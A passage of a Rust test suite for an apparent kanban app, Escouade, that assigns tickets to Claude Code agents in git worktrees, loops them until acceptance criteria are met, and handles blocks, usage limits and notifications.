    h.core.erase_closed_project(&q.id).unwrap();
    assert!(!dir.exists());
}

#[tokio::test]
async fn deleting_a_ticket_in_progress_archives_its_agent_and_keeps_its_worktree() {
    let h = harness("tk-delete-doing");
    let (p, _) = h.project(true).await;
    // Without "Supprimer le worktree" (with it, see ESC-143's tests below).
    h.set_board(&p.id, |s| {
        s.autopilot = false;
        s.cleanup = false;
    });
    let a = h.core.create_agent(&p.id, None).await.unwrap();
    let worktree = a.meta.worktree.clone().expect("worktree created").path;
    let t = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Doing;
            t.agent_id = Some(a.meta.id.clone());
            Ok(())
        })
        .unwrap();
    assert!(!h.agent(&a.meta.id).archived);
    h.core.ticket_delete(&t.id).await.unwrap();
    assert!(h.core.ticket(&t.id).is_err());
    assert!(h.agent(&a.meta.id).archived);
    assert!(std::path::Path::new(&worktree).is_dir());
    assert!(h
        .events
        .lock()
        .iter()
        .any(|e| e["type"] == "ticketRemoved" && e["id"] == t.id.as_str()));
    // A ticket whose agent is already gone is deleted all the same.
    let u = h
        .core
        .ticket_create(&p.id, draft("Deux", &[], 5))
        .await
        .unwrap();
    h.core
        .edit_ticket(&u.id, |t| {
            t.column = Column::Review;
            t.agent_id = Some("disparu".into());
            Ok(())
        })
        .unwrap();
    h.core.ticket_delete(&u.id).await.unwrap();
    assert!(h.core.ticket(&u.id).is_err());
    assert!(h.core.ticket_delete(&u.id).await.is_err());
}

#[tokio::test]
async fn only_a_ticket_to_do_is_started_or_moved_to_the_top() {
    let h = harness("tk-start");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.autopilot = false;
        s.max_parallel = 1;
    });
    let a = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Deux", &[], 5))
        .await
        .unwrap();
    // B holds the only place: A, launched by hand, waits for it.
    let rank = h.ticket(&b.id).rank;
    h.core
        .edit_ticket(&b.id, |t| {
            t.column = Column::Doing;
            Ok(())
        })
        .unwrap();
    assert!(!a.forced);
    h.core.ticket_start(&a.id).unwrap();
    h.core.schedule_now().await;
    assert_eq!(
        (h.ticket(&a.id).forced, h.ticket(&a.id).column),
        (true, Column::Todo)
    );
    assert!(h.events.lock().iter().any(|e| e["type"] == "ticket"
        && e["ticket"]["id"] == a.id.as_str()
        && e["ticket"]["forced"] == true));
    // A ticket that left "À faire" is neither started again nor moved to the top.
    assert!(h.core.ticket_start(&b.id).is_err());
    assert!(!h.ticket(&b.id).forced);
    assert!(h.core.ticket_prioritize(&b.id).is_err());
    assert_eq!(h.ticket(&b.id).rank, rank);
    assert!(h.core.ticket_start("inconnu").is_err());
    assert!(h.core.ticket_prioritize("inconnu").is_err());
}

#[tokio::test]
async fn a_ticket_comes_after_others_of_its_project_but_never_in_a_loop() {
    let h = harness("tk-after-cycle");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let one = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    // Another project's ticket (a stale window) is left out, and so is one that is gone.
    h.core.tickets.write().push(Ticket {
        id: "ailleurs".into(),
        project_id: "autre".into(),
        key: "AUT-1".into(),
        ..Default::default()
    });
    let mut wanted = draft_after("Deux", &[&one, &one]);
    wanted
        .after
        .extend(["ailleurs".to_string(), "disparu".to_string()]);
    let two = h.core.ticket_create(&p.id, wanted).await.unwrap();
    assert_eq!(two.after, [one.id.as_str()]);
    let three = h
        .core
        .ticket_create(&p.id, draft_after("Trois", &[&two]))
        .await
        .unwrap();
    assert_eq!(h.ticket(&three.id).after, [two.id.as_str()]);
    // DEM-1 after DEM-3, which waits for DEM-2, which waits for DEM-1: refused, and so is DEM-1
    // after DEM-2 directly.
    let refusal = |after: &Ticket| {
        h.core
            .ticket_update(&one.id, draft_after("Un", &[after]))
            .unwrap_err()
            .to_string()
    };
    assert_eq!(
        refusal(&three),
        "DEM-3 attend déjà DEM-1 (directement ou non)."
    );
    assert_eq!(
        refusal(&two),
        "DEM-2 attend déjà DEM-1 (directement ou non)."
    );
    assert!(h.ticket(&one.id).after.is_empty());
    // A ticket never waits for itself.
    let edited = h
        .core
        .ticket_update(&one.id, draft_after("Un", &[&one]))
        .unwrap();
    assert!(edited.after.is_empty());
    // DEM-3 after DEM-1 as well is no loop; the form gives the whole list again.
    let edited = h
        .core
        .ticket_update(&three.id, draft_after("Trois", &[&two, &one]))
        .unwrap();
    assert_eq!(edited.after, [two.id.as_str(), one.id.as_str()]);
    assert!(h.events.lock().iter().any(|e| e["type"] == "ticket"
        && e["ticket"]["id"] == three.id.as_str()
        && e["ticket"]["after"] == json!([two.id, one.id])));
    let edited = h
        .core
        .ticket_update(&three.id, draft("Trois", &[], 5))
        .unwrap();
    assert!(edited.after.is_empty());
}

#[tokio::test]
async fn a_deleted_ticket_is_waited_for_by_no_other() {
    let h = harness("tk-after-delete");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let one = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    let two = h
        .core
        .ticket_create(&p.id, draft("Deux", &[], 5))
        .await
        .unwrap();
    let three = h
        .core
        .ticket_create(&p.id, draft_after("Trois", &[&one, &two]))
        .await
        .unwrap();
    let four = h
        .core
        .ticket_create(&p.id, draft_after("Quatre", &[&one]))
        .await
        .unwrap();
    h.core.ticket_delete(&one.id).await.unwrap();
    assert_eq!(h.ticket(&three.id).after, [two.id.as_str()]);
    assert!(h.ticket(&four.id).after.is_empty());
    // The window is told of each.
    let told = |id: &str| {
        h.events
            .lock()
            .iter()
            .rev()
            .find(|e| e["type"] == "ticket" && e["ticket"]["id"] == id)
            .map(|e| e["ticket"]["after"].clone())
    };
    assert_eq!(told(&three.id), Some(json!([two.id])));
    assert_eq!(told(&four.id), Some(json!([])));
}

#[tokio::test]
async fn the_usage_statistics_tell_a_ticket_launched_by_hand_from_one_the_autopilot_started() {
    let h = harness("tk-telemetry");
    h.core.set_telemetry(true).unwrap();
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let by_hand = h
        .core
        .ticket_create(&p.id, draft("À la main [ok]", &[], 5))
        .await
        .unwrap();
    h.core.ticket_start(&by_hand.id).unwrap();
    h.wait_ticket(&by_hand.id, "to test", |t| t.column == Column::Review)
        .await;
    h.set_board(&p.id, |s| s.autopilot = true);
    let alone = h
        .core
        .ticket_create(&p.id, draft("Seul [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&alone.id, "to test", |t| t.column == Column::Review)
        .await;
    let started: Vec<Value> = h
        .core
        .telemetry
        .pending()
        .into_iter()
        .filter(|e| e["eventName"] == "ticket_started")
        .map(|e| e["props"]["by"].clone())
        .collect();
    assert_eq!(started, [json!("user"), json!("autopilot")]);
}

#[tokio::test]
async fn a_ticket_starts_once_those_it_comes_after_are_done_and_the_next_one_goes_meanwhile() {
    let h = harness("tk-after-start");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.autopilot = false;
        s.action = "keep".into();
    });
    let first = h
        .core
        .ticket_create(&p.id, draft("Avant [ok]", &[], 5))
        .await
        .unwrap();
    let then = h
        .core
        .ticket_create(&p.id, draft_after("Ensuite [ok]", &[&first]))
        .await
        .unwrap();
    let other = h
        .core
        .ticket_create(&p.id, draft("Autre [ok]", &[], 5))
        .await
        .unwrap();
    // Two places: the first ticket, and the next one that waits for nothing.
    h.set_board(&p.id, |s| s.autopilot = true);
    for id in [&first.id, &other.id] {
        h.wait_ticket(id, "to test", |t| t.column == Column::Review)
            .await;
    }
    // Places are free, but the ticket it comes after is not done yet.
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&then.id).column, Column::Todo);
    h.core.ticket_approve(&first.id).await.unwrap();
    assert_eq!(h.ticket(&first.id).column, Column::Done);
    h.wait_ticket(&then.id, "to test", |t| t.column == Column::Review)
        .await;
}

// ---------- the scheduler and the loop of a ticket ----------

#[tokio::test]
async fn a_ticket_gets_an_agent_on_its_own_branch_and_loops_until_its_criteria_are_met() {
    let h = harness("tk-loop");
    // Tickets get a worktree even when the project's agents do not.
    let (p, r) = h.project(false).await;
    ignore(&r, ".env");
    std::fs::write(r.join(".env"), "SECRET=1\n").unwrap();
    let t = h
        .core
        .ticket_create(
            &p.id,
            draft(
                "Ajouter le fichier",
                &["Le fichier existe", "Il dit sa boucle"],
                5,
            ),
        )
        .await
        .unwrap();
    h.wait_ticket(&t.id, "ticket to test", |t| t.column == Column::Review)
        .await;
    let t = h.ticket(&t.id);
    assert_eq!((t.iteration, t.partial, t.loops), (2, false, 2));
    assert!(t.criteria.iter().all(|c| c.ok && c.note == "vérifié"));
    // The agent's last account of what is in place is kept on the ticket.
    assert_eq!(t.progress, ["Fichier dem-1.txt écrit", "Boucle 2 faite"]);
    let a = h.agent_of(&t.id);
    assert_eq!(a.name, "dem-1-ajouter-le-fichier");
    assert_eq!(a.ticket_id.as_deref(), Some(t.id.as_str()));
    let base = a.port_base.unwrap();
    assert!(base >= 4100 && base.is_multiple_of(10));
    let wt = a.worktree.clone().unwrap();
    assert_eq!(
        (wt.branch.as_str(), wt.base_branch.as_str()),
        ("ticket/dem-1", "main")
    );
    let dir = Path::new(&wt.path);
    assert_eq!(
        std::fs::read_to_string(dir.join("dem-1.txt")).unwrap(),
        "Boucle 2\n"
    );
    // The project's files to copy are in its worktree.
    assert_eq!(
        std::fs::read_to_string(dir.join(".env")).unwrap(),
        "SECRET=1\n"
    );
    // The protocol rides along, on one line, with the ticket's criteria and its ports.
    let argv = h.launches(dir).pop().unwrap();
    let i = argv
        .iter()
        .position(|x| x == "--append-system-prompt")
        .unwrap();
    assert!(
        argv[i + 1].contains("le ticket DEM-1")
            && argv[i + 1].contains("Critères d'acceptation (2)")
            && argv[i + 1].contains(&format!("Ports réservés à ce worktree : {base} à")),
        "{}",
        argv[i + 1]
    );
    // The first message, then the next loop with what was missing.
    let sent: Vec<String> = h
        .stdin_messages(dir)
        .iter()
        .map(|m| {
            m["message"]["content"]
                .as_str()
                .unwrap_or_default()
                .to_string()
        })
        .collect();
    assert!(
        sent[0].starts_with("Ticket DEM-1 : Ajouter le fichier"),
        "{sent:?}"
    );
    assert!(
        sent[1].starts_with("Boucle 2/5. Critères non atteints : 2 (reste le critère 2)"),
        "{sent:?}"
    );
    // Notified once when ready; never per turn.
    h.wait("notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with("DEM-1 prêt à tester"))
    })
    .await;
    let alerts = h.alerts();
    assert_eq!(
        alerts
            .iter()
            .filter(|x| x.ends_with("DEM-1 prêt à tester"))
            .count(),
        1,
        "{alerts:?}"
    );
    // None from the agent's own end of turn (titled with the project and the agent).
    assert!(
        !alerts.iter().any(|x| x.starts_with("demo · ")),
        "{alerts:?}"
    );
    // Titled with the project's name.
    assert!(alerts.contains(&"demo | DEM-1 prêt à tester".to_string()));
}

#[tokio::test]
async fn a_tickets_agent_gets_its_images_as_image_blocks_with_its_first_message_only() {
    let h = harness("tk-images-first");
    let (p, _) = h.project(false).await;
    let (png, webp) = (
        b"\x89PNG\r\n\x1a\ncapture".as_slice(),
        b"RIFF\0\0\0\0WEBPVP8 maquette".as_slice(),
    );
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![
                    new_image("capture.png", "image/png", png),
                    new_image("maquette.webp", "image/webp", webp),
                ]),
                ..draft("Corriger le bouton", &["Il est bleu", "Il est rond"], 5)
            },
        )
        .await
        .unwrap();
    h.wait_ticket(&t.id, "ticket to test", |t| t.column == Column::Review)
        .await;
    let sent = h.stdin_messages(&h.worktree_of(&t.id));
    let first = sent[0]["message"]["content"].as_array().unwrap();
    assert_eq!(
        first[..2],
        [
            json!({ "type": "image", "source": { "type": "base64", "media_type": "image/png", "data": b64(png) } }),
            json!({ "type": "image", "source": { "type": "base64", "media_type": "image/webp", "data": b64(webp) } }),
        ]
    );
    assert_eq!(first.len(), 3);
    let text = first[2]["text"].as_str().unwrap();
    assert!(
        text.starts_with("Ticket DEM-1 : Corriger le bouton"),
        "{first:?}"
    );
    // The message says what they are for.
    assert!(
        text.contains("Les 2 images jointes illustrent le ticket."),
        "{text}"
    );
    // They stay in its session: the next loop is its text alone.
    assert!(
        sent[1]["message"]["content"]
            .as_str()
            .is_some_and(|m| m.starts_with("Boucle 2/5.")),
        "{sent:?}"
    );
    // The conversation shows them with the message.
    let agent = h.agent_of(&t.id).id;
    let user = h
        .items(&agent)
        .into_iter()
        .find(|i| i["kind"] == "user")
        .unwrap();
    assert_eq!(user["images"], 2);
}

#[tokio::test]
async fn an_image_gone_from_the_tickets_folder_is_told_to_its_agent_by_name() {
    let h = harness("tk-images-missing");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let (png, webp) = (
        b"\x89PNG\r\n\x1a\ncapture".as_slice(),
        b"RIFF\0\0\0\0WEBPVP8 maquette".as_slice(),
    );
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                images: Some(vec![
                    new_image("capture.png", "image/png", png),
                    new_image("maquette.webp", "image/webp", webp),
                ]),
                ..draft("Corriger le bouton [ok]", &["Il est bleu"], 5)
            },
        )
        .await
        .unwrap();
    // One of the files goes before the start (the folder cleaned by hand, say).
    let dir = h.core.data.ticket_dir(&t.id);
    std::fs::remove_file(dir.join(&t.images[0].file)).unwrap();
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "ticket to test", |t| t.column == Column::Review)
        .await;
    let sent = h.stdin_messages(&h.worktree_of(&t.id));
    let first = sent[0]["message"]["content"].as_array().unwrap();
    // The image still there is attached, the other one is not.
    assert_eq!(
        first[..1],
        [
            json!({ "type": "image", "source": { "type": "base64", "media_type": "image/webp", "data": b64(webp) } }),
        ]
    );
    assert_eq!(first.len(), 2, "{first:?}");
    // The agent is told it is one image, and which one it lacks.
    let text = first[1]["text"].as_str().unwrap();
    assert!(
        text.starts_with("Ticket DEM-1 : Corriger le bouton")
            && text.contains("L’image jointe illustre le ticket.")
            && text.contains("Image absente du dossier du ticket, non jointe : capture.png."),
        "{text}"
    );
}

#[tokio::test]
async fn a_ticket_is_told_its_protocol_and_its_loops_in_the_language_of_the_texts_for_claude() {
    let h = harness("tk-loop-en");
    let (p, _) = h.project(false).await;
    h.set_settings(|s| s.claude_language = "en".into());
    let t = h
        .core
        .ticket_create(
            &p.id,
            draft("Add the file", &["The file exists", "It says its loop"], 5),
        )
        .await
        .unwrap();
    h.wait_ticket(&t.id, "ticket to test", |t| t.column == Column::Review)
        .await;
    // The fake agent read the English protocol and messages as it reads the French ones.
    let t = h.ticket(&t.id);
    assert_eq!((t.iteration, t.partial, t.loops), (2, false, 2));
    let a = h.agent_of(&t.id);
    let base = a.port_base.unwrap();
    let dir = PathBuf::from(a.worktree.unwrap().path);
    assert_eq!(
        std::fs::read_to_string(dir.join("dem-1.txt")).unwrap(),
        "Boucle 2\n"
    );
    let argv = h.launches(&dir).pop().unwrap();
    let i = argv
        .iter()
        .position(|x| x == "--append-system-prompt")
        .unwrap();
    let protocol = &argv[i + 1];
    assert!(
        protocol
            .starts_with("You are working autonomously on Escouade ticket DEM-1 “Add the file”.")
            && protocol
                .contains("Acceptance criteria (2): 1) The file exists; 2) It says its loop.")
            && protocol.contains(&format!("Ports reserved for this worktree: {base} to")),
        "{protocol}"
    );
    let sent: Vec<String> = h
        .stdin_messages(&dir)
        .iter()
        .map(|m| {
            m["message"]["content"]
                .as_str()
                .unwrap_or_default()
                .to_string()
        })
        .collect();
    assert!(
        sent[0].starts_with("Ticket DEM-1: Add the file\n")
            && sent[0].ends_with(
                "Loop 1/5. Work until every criterion is met, then end with the report."
            ),
        "{sent:?}"
    );
    assert!(
        sent[1].starts_with("Loop 2/5. Criteria not met: 2 (reste le critère 2)"),
        "{sent:?}"
    );
}

#[tokio::test]
async fn a_ticket_out_of_loops_goes_to_test_as_a_partial_goal() {
    let h = harness("tk-partial");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Jamais fini [jamais]", &["Impossible"], 3))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "partial", |t| t.column == Column::Review)
        .await;
    let t = h.ticket(&t.id);
    assert_eq!((t.iteration, t.partial), (3, true));
    assert_eq!(t.criteria[0].note, "reste le critère 1");
    assert_eq!(t.progress, ["Fichier dem-1.txt écrit", "Boucle 3 faite"]);
}

#[tokio::test]
async fn a_ticket_without_report_is_reminded_once_then_blocked_and_gives_its_place_up() {
    let h = harness("tk-no-report");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.max_parallel = 1);
    let a = h
        .core
        .ticket_create(&p.id, draft("Muet [sans-bilan]", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Suivant [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&a.id, "blocked", |t| t.blocked.is_some())
        .await;
    let ta = h.ticket(&a.id);
    assert_eq!(
        (ta.column, ta.blocked.as_deref(), ta.iteration),
        (Column::Doing, Some("Bilan des critères manquant"), 1)
    );
    assert_eq!(
        h.last_sent(&h.worktree_of(&a.id)),
        "Termine par le bilan des critères (bloc escouade)."
    );
    // Blocked, it holds no place: the next ticket starts.
    h.wait_ticket(&b.id, "next ticket to test", |t| t.column == Column::Review)
        .await;
    h.wait("notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with("DEM-1 bloqué : Bilan des critères manquant"))
    })
    .await;
}

#[tokio::test]
async fn without_the_autopilot_a_ticket_waits_until_launched_by_hand() {
    let h = harness("tk-manual");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("À la main [ok]", &[], 5))
        .await
        .unwrap();
    h.core.schedule_now().await;
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    assert!(!h.ticket(&t.id).forced);
}

#[tokio::test]
async fn a_tickets_agent_has_the_remote_control_a_setting_gives_it() {
    let h = harness("tk-remote");
    let (p, _) = h.project(true).await;
    let mut project = h.core.project(&p.id).unwrap();
    project.remote_control = true;
    h.core.update_project(project).unwrap();
    let t = h
        .core
        .ticket_create(&p.id, draft("Long travail [lent]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &t.id).await;
    h.wait("its remote control", |h| {
        let m = h.agent(&aid);
        m.remote_control && m.remote_source == Some(RemoteSource::Project) && m.remote_url.is_some()
    })
    .await;
}

#[tokio::test]
async fn a_ticket_whose_agent_dies_is_blocked_and_frees_its_place() {
    let h = harness("tk-crash");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.max_parallel = 1);
    let a = h
        .core
        .ticket_create(&p.id, draft("Faire crash le faux claude", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Ensuite [ok]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&a.id, "blocked", |t| t.blocked.is_some())
        .await;
    assert_eq!(
        h.ticket(&a.id).blocked.as_deref(),
        Some("Erreur : Claude Code s'est arrêté (code 3)")
    );
    h.wait_ticket(&b.id, "the next one", |t| t.column != Column::Todo)
        .await;
    // The board tells, not the agent's own end of turn.
    h.wait("notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with("DEM-1 bloqué : Erreur : Claude Code s'est arrêté (code 3)"))
    })
    .await;
    let alerts = h.alerts();
    assert!(
        !alerts.iter().any(|x| x.starts_with("demo · ")),
        "{alerts:?}"
    );
}

#[tokio::test]
async fn a_ticket_whose_agent_cannot_start_is_blocked_and_the_next_one_gets_its_place() {
    let h = harness("tk-start-fail");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.autopilot = false;
        s.max_parallel = 1;
    });
    let a = h
        .core
        .ticket_create(&p.id, draft("Un [ok]", &[], 5))
        .await
        .unwrap();
    let b = h
        .core
        .ticket_create(&p.id, draft("Deux [ok]", &[], 5))
        .await
        .unwrap();
    // No worktree can be made: git says why on several lines.
    fail_checkouts(&r);
    // The passes asked for so far had nothing to start; from here, a single pass.
    h.wait_board_idle().await;
    for id in [&a.id, &b.id] {
        h.core
            .edit_ticket(id, |t| {
                t.forced = true;
                Ok(())
            })
            .unwrap();
    }
    h.core.schedule_now().await;
    // That pass had one place, for A, which could not start: blocked with the first line only.
    let ta = h.ticket(&a.id);
    let reason = ta.blocked.clone().unwrap();
    assert_eq!(ta.column, Column::Doing);
    assert!(
        reason.starts_with("Erreur : worktree du ticket non créé: ")
            && !reason.contains('\n')
            && !reason.contains("ligne"),
        "{reason:?}"
    );
    // Blocked, it holds no place: the next one is tried at once.
    h.wait_ticket(&b.id, "the next one tried", |t| t.blocked.is_some())
        .await;
    h.wait("notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with(&format!("DEM-1 bloqué : {reason}")))
    })
    .await;
}

#[test]
fn a_block_reason_is_one_line_the_one_where_git_says_why_when_there_is_one() {
    // git's `fatal:` line, after the context the app gave.
    let e = anyhow::anyhow!("Preparing worktree (new branch 'ticket/dem-1')\nfatal: refusé")
        .context("worktree du ticket non créé");
    assert_eq!(
        error_reason(&e),
        "Erreur : worktree du ticket non créé: fatal: refusé"
    );
    assert_eq!(
        error_reason(&anyhow::anyhow!("\n  \nfatal: seul")),
        "Erreur : fatal: seul"
    );
    // Or its `error:` line, under every context.
    let e = anyhow::anyhow!(
        "Switched to a new branch\nerror: pathspec 'x' did not match\nhint: try again"
    )
    .context("checkout")
    .context("préparation");
    assert_eq!(
        error_reason(&e),
        "Erreur : préparation: checkout: error: pathspec 'x' did not match"
    );
    // Else its first line.
    let e = anyhow::anyhow!("ligne un\nligne deux").context("étape");
    assert_eq!(error_reason(&e), "Erreur : étape: ligne un");
}

#[tokio::test]
async fn no_ticket_starts_while_claude_code_cannot_be_found() {
    let h = harness("tk-no-claude");
    let (p, r) = h.project(false).await;
    let claude = h.core.settings.read().claude_path.clone();
    h.lose_claude();
    let t = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.core.schedule_now().await;
    h.wait_board_idle().await;
    // Nothing made, nothing blocked: the ticket waits for Claude Code.
    let waiting = h.ticket(&t.id);
    assert_eq!(
        (waiting.column, waiting.agent_id, waiting.blocked),
        (Column::Todo, None, None)
    );
    assert_eq!(git(&r, &["branch", "--list", "ticket/*"]), "");
    assert!(!r.join(".claude").join("worktrees").exists());
    assert!(h.alerts().is_empty(), "{:?}", h.alerts());
    // Its path set right in the settings: the ticket starts.
    let fixed = Settings {
        claude_path: claude,
        ..h.core.settings.read().clone()
    };
    h.core.save_settings(fixed).unwrap();
    h.wait_ticket(&t.id, "started once found", |t| t.column == Column::Review)
        .await;
}

#[tokio::test]
async fn a_ticket_agents_question_still_calls_for_the_user() {
    let h = harness("tk-question");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Choisir [question] [ok]", &[], 5))
        .await
        .unwrap();
    h.wait("question notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with(" | Quelle base de données ?"))
    })
    .await;
    let id = h.ticket(&t.id).agent_id.unwrap();
    h.core
        .answer_question(
            &id,
            "req_question",
            json!({ "Quelle base de données ?": "SQLite" }),
        )
        .unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    h.wait("ready notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with("DEM-1 prêt à tester"))
    })
    .await;
    // The question was for the user; the end of the turn is the board's to tell.
    let alerts = h.alerts();
    let from_the_agent: Vec<_> = alerts.iter().filter(|x| x.starts_with("demo · ")).collect();
    assert!(
        matches!(
            from_the_agent[..],
            [x] if x.starts_with("demo · dem-1-") && x.ends_with(" | Quelle base de données ?")
        ),
        "{alerts:?}"
    );
}

#[tokio::test]
async fn a_tickets_notifications_follow_the_tickets_choice_alone() {
    let h = harness("tk-notify-choice");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Choix [ok]", &[], 5))
        .await
        .unwrap();
    h.core.settings.write().notify_for.tickets = false;
    h.core.notify_ticket(&t.id, true);
    h.core.notify_ticket(&t.id, false);
    assert!(h.alerts().is_empty(), "{:?}", h.alerts());
    // Every other choice off, this one on: the ticket is told.
    h.core.settings.write().notify_for = NotifyFor {
        questions: false,
        done: false,
        errors: false,
        tickets: true,
        ..NotifyFor::default()
    };
    h.core.notify_ticket(&t.id, true);
    assert_eq!(h.alerts(), ["demo | DEM-1 prêt à tester"]);
}

#[tokio::test]
async fn a_turn_stopped_by_the_usage_limit_leaves_a_blocked_ticket_as_it_is() {
    let h = harness("tk-limit-blocked");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Bloqué", &["Un"], 5))
        .await
        .unwrap();
    let a = h
        .core
        .create_agent_with(
            &p.id,
            AgentOptions {
                ticket_id: Some(t.id.clone()),
                ..Default::default()
            },
        )
        .await
        .unwrap()
        .meta
        .id;
    // Its resume was lost (cancelled, turned off, failed) and that blocked it, before the board
    // read the turn the limit stopped: that late reading changes nothing.
    h.core
        .edit_ticket(&t.id, |t| {
            t.column = Column::Doing;
            t.iteration = 1;
            t.agent_id = Some(a.clone());
            t.blocked = Some(no_claude());
            Ok(())
        })
        .unwrap();
    h.core.agent(&a).unwrap().lock().meta.resume_at = Some(now_ms() + 3_600_000);
    h.core.turn_ended(&a, TurnEnd::Limited).await;
    assert_eq!(
        h.ticket(&t.id).blocked.as_deref(),
        Some(no_claude().as_str())
    );
    h.core.agent(&a).unwrap().lock().meta.resume_at = None;
    h.core.turn_ended(&a, TurnEnd::Limited).await;
    assert_eq!(
        h.ticket(&t.id).blocked.as_deref(),
        Some(no_claude().as_str())
    );
    assert!(h.alerts().is_empty(), "{:?}", h.alerts());
    // Not blocked, with no resume to wait for, it is.
    h.core
        .edit_ticket(&t.id, |t| {
            t.blocked = None;
            Ok(())
        })
        .unwrap();
    h.core.turn_ended(&a, TurnEnd::Limited).await;
    assert_eq!(
        h.ticket(&t.id).blocked.as_deref(),
        Some("Erreur : limite d'usage atteinte")
    );
    assert_eq!(
        h.alerts(),
        ["demo | DEM-1 bloqué : Erreur : limite d'usage atteinte"]
    );
}

#[tokio::test]
async fn a_ticket_stopped_by_the_usage_limit_waits_and_nothing_starts_until_the_quota_resets() {
    let h = harness("tk-quota");
    let (p, _) = h.project(false).await;
    let a = h
        .core
        .ticket_create(&p.id, draft("Atteindre la limite", &[], 5))
        .await
        .unwrap();
    h.wait_resume_planned(&a.id).await;
    let ta = h.ticket(&a.id);
    assert_eq!((ta.column, ta.blocked.clone()), (Column::Doing, None));
    // A place is free, but an agent waits for its quota: nothing starts.
    let b = h
        .core
        .ticket_create(&p.id, draft("Patienter [ok]", &[], 5))
        .await
        .unwrap();
    h.core.schedule_now().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    // Its resume cancelled, the ticket would wait forever: blocked, it gives its place up.
    h.set_board(&p.id, |s| s.max_parallel = 1);
    h.core
        .cancel_resume(ta.agent_id.as_deref().unwrap())
        .unwrap();
    assert_eq!(
        h.ticket(&a.id).blocked.as_deref(),
        Some("Erreur : limite d'usage atteinte")
    );
    h.wait("notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with("DEM-1 bloqué : Erreur : limite d'usage atteinte"))
    })
    .await;
    // The next one would meet the limit too: none starts in its place before the quota resets
    // (the fake CLI's 5-hour window, used up, ends in an hour), and the margin after it.
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    assert_eq!(h.pauses().last().unwrap()["reason"], "window");
    h.pause_tick_after(3_600_000 + RESUME_MARGIN_MS + 1_000);
    h.wait_ticket(&b.id, "started after the quota", |t| {
        t.column != Column::Todo
    })
    .await;
    assert_eq!(h.pauses().last(), Some(&Value::Null));
}

#[tokio::test]
async fn turning_the_automatic_resume_off_blocks_the_ticket_that_waited_for_it() {
    let h = harness("tk-quota-off");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.max_parallel = 1);
    let a = h
        .core
        .ticket_create(&p.id, draft("Atteindre la limite", &[], 5))
        .await
        .unwrap();
    h.wait_resume_planned(&a.id).await;
    let b = h
        .core
        .ticket_create(&p.id, draft("Ensuite [ok]", &[], 5))
        .await
        .unwrap();
    h.set_settings(|s| s.auto_resume = false);
    assert_eq!(
        h.ticket(&a.id).blocked.as_deref(),
        Some("Erreur : limite d'usage atteinte")
    );
    h.wait("notified", |h| {
        h.alerts()
            .iter()
            .any(|x| x.ends_with("DEM-1 bloqué : Erreur : limite d'usage atteinte"))
    })
    .await;
    // Nothing starts in its place: the next one would meet the limit too.
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&b.id).column, Column::Todo);
    assert!(h.pauses().last().unwrap().is_object());
    // Until "Reprendre maintenant", which lifts the pause after the limit and the window's.
    h.core.autopilot_resume();
    h.wait_ticket(&b.id, "started on « Reprendre maintenant »", |t| {
        t.column != Column::Todo
    })
    .await;
    assert_eq!(h.pauses().last(), Some(&Value::Null));
}

#[tokio::test]
async fn a_usage_limit_with_no_resume_blocks_its_ticket_and_pauses_the_autopilot_for_30_minutes() {
    let h = harness("tk-quota-pause");
    let (p, _) = h.project(false).await;
